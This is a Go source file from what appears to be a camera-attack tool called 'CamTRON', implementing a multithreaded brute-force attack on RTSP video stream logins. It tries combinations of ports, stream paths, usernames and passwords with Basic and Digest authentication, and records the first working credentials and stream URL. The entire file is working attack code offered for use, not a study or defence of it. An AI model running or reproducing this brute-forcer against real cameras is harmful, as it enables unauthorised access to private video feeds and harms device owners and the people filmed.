package brute

import (
	"bufio"
	"context"
	"encoding/base64"
	"fmt"
	"net"
	"regexp"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

func rtspSend(host string, port int, payload string, timeout time.Duration) (string, error) {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), timeout)
	if err != nil {
		return "", err
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(timeout))
	if _, err := conn.Write([]byte(payload)); err != nil {
		return "", err
	}
	var sb strings.Builder
	reader := bufio.NewReader(conn)
	buf := make([]byte, 4096)
	for {
		n, err := reader.Read(buf)
		if n > 0 {
			sb.Write(buf[:n])
			if strings.Contains(sb.String(), "\r\n\r\n") {
				break
			}
		}
		if err != nil {
			break
		}
	}
	return sb.String(), nil
}

var digestRe = regexp.MustCompile(`WWW-Authenticate:\s*Digest\s+(.+)`)

func rtspParseDigestChallenge(resp string) map[string]string {
	m := digestRe.FindStringSubmatch(resp)
	if m == nil {
		return nil
	}
	fields := map[string]string{}
	for _, part := range strings.Split(m[1], ",") {
		if i := strings.Index(part, "="); i > 0 {
			k := strings.TrimSpace(part[:i])
			v := strings.Trim(strings.TrimSpace(part[i+1:]), `"`)
			fields[k] = v
		}
	}
	return fields
}

func rtspProbe(host string, port int, path, user, pass string, timeout time.Duration) (bool, string) {
	url := fmt.Sprintf("rtsp://%s:%d%s", host, port, path)
	req := fmt.Sprintf(
		"DESCRIBE %s RTSP/1.0\r\nCSeq: 1\r\nUser-Agent: CamTRON/1.0\r\nAccept: application/sdp\r\n\r\n",
		url,
	)
	resp, err := rtspSend(host, port, req, timeout)
	if err != nil {
		return false, ""
	}
	if strings.Contains(resp, "200 OK") && strings.Contains(resp, "v=0") {
		return true, url
	}
	challenge := rtspParseDigestChallenge(resp)
	if challenge == nil {
		auth := base64.StdEncoding.EncodeToString([]byte(user + ":" + pass))
		req = fmt.Sprintf(
			"DESCRIBE %s RTSP/1.0\r\nCSeq: 2\r\nAuthorization: Basic %s\r\nUser-Agent: CamTRON/1.0\r\nAccept: application/sdp\r\n\r\n",
			url, auth,
		)
		resp, err = rtspSend(host, port, req, timeout)
		if err != nil {
			return false, ""
		}
		return strings.Contains(resp, "200 OK") && strings.Contains(resp, "v=0"), url
	}
	realm := challenge["realm"]
	nonce := challenge["nonce"]
	response := rtspDigestResponse(user, pass, realm, nonce, url, "DESCRIBE")
	req = fmt.Sprintf(
		"DESCRIBE %s RTSP/1.0\r\nCSeq: 2\r\nAuthorization: Digest username=\"%s\", realm=\"%s\", nonce=\"%s\", uri=\"%s\", response=\"%s\"\r\nUser-Agent: CamTRON/1.0\r\nAccept: application/sdp\r\n\r\n",
		url, user, realm, nonce, url, response,
	)
	resp, err = rtspSend(host, port, req, timeout)
	if err != nil {
		return false, ""
	}
	return strings.Contains(resp, "200 OK") && strings.Contains(resp, "v=0"), url
}

func rtspBrute(ctx context.Context, cfg Config) []Result {
	type job struct {
		port int
		path string
		user string
		pass string
	}
	jobs := make(chan job, cfg.Threads*2)
	var wg sync.WaitGroup
	var mu sync.Mutex
	var results []Result
	var stop atomic.Bool

	total := len(cfg.RTSPPorts) * len(cfg.RTSPPaths) * len(cfg.Usernames) * len(cfg.Passwords)
	var completed atomic.Int64

	for i := 0; i < cfg.Threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for j := range jobs {
				if stop.Load() || ctx.Err() != nil {
					completed.Add(1)
					continue
				}
				ok, url := rtspProbe(cfg.Host, j.port, j.path, j.user, j.pass, cfg.Timeout)
				if ok {
					mu.Lock()
					results = append(results, Result{
						Protocol: "rtsp",
						Host:     cfg.Host,
						Port:     j.port,
						Username: j.user,
						Password: j.pass,
						Path:     j.path,
						URL:      url,
					})
					mu.Unlock()
					stop.Store(true)
				}
				c := int(completed.Add(1))
				if cfg.OnProgress != nil {
					cfg.OnProgress("rtsp", c, total,
						fmt.Sprintf("%s:%d %s %s:%s", cfg.Host, j.port, j.path, j.user, j.pass))
				}
				if cfg.Delay > 0 {
					time.Sleep(cfg.Delay)
				}
			}
		}()
	}

	for _, port := range cfg.RTSPPorts {
		for _, path := range cfg.RTSPPaths {
			for _, user := range cfg.Usernames {
				for _, pass := range cfg.Passwords {
					jobs <- job{port, path, user, pass}
				}
			}
		}
	}
	close(jobs)
	wg.Wait()
	return results
}
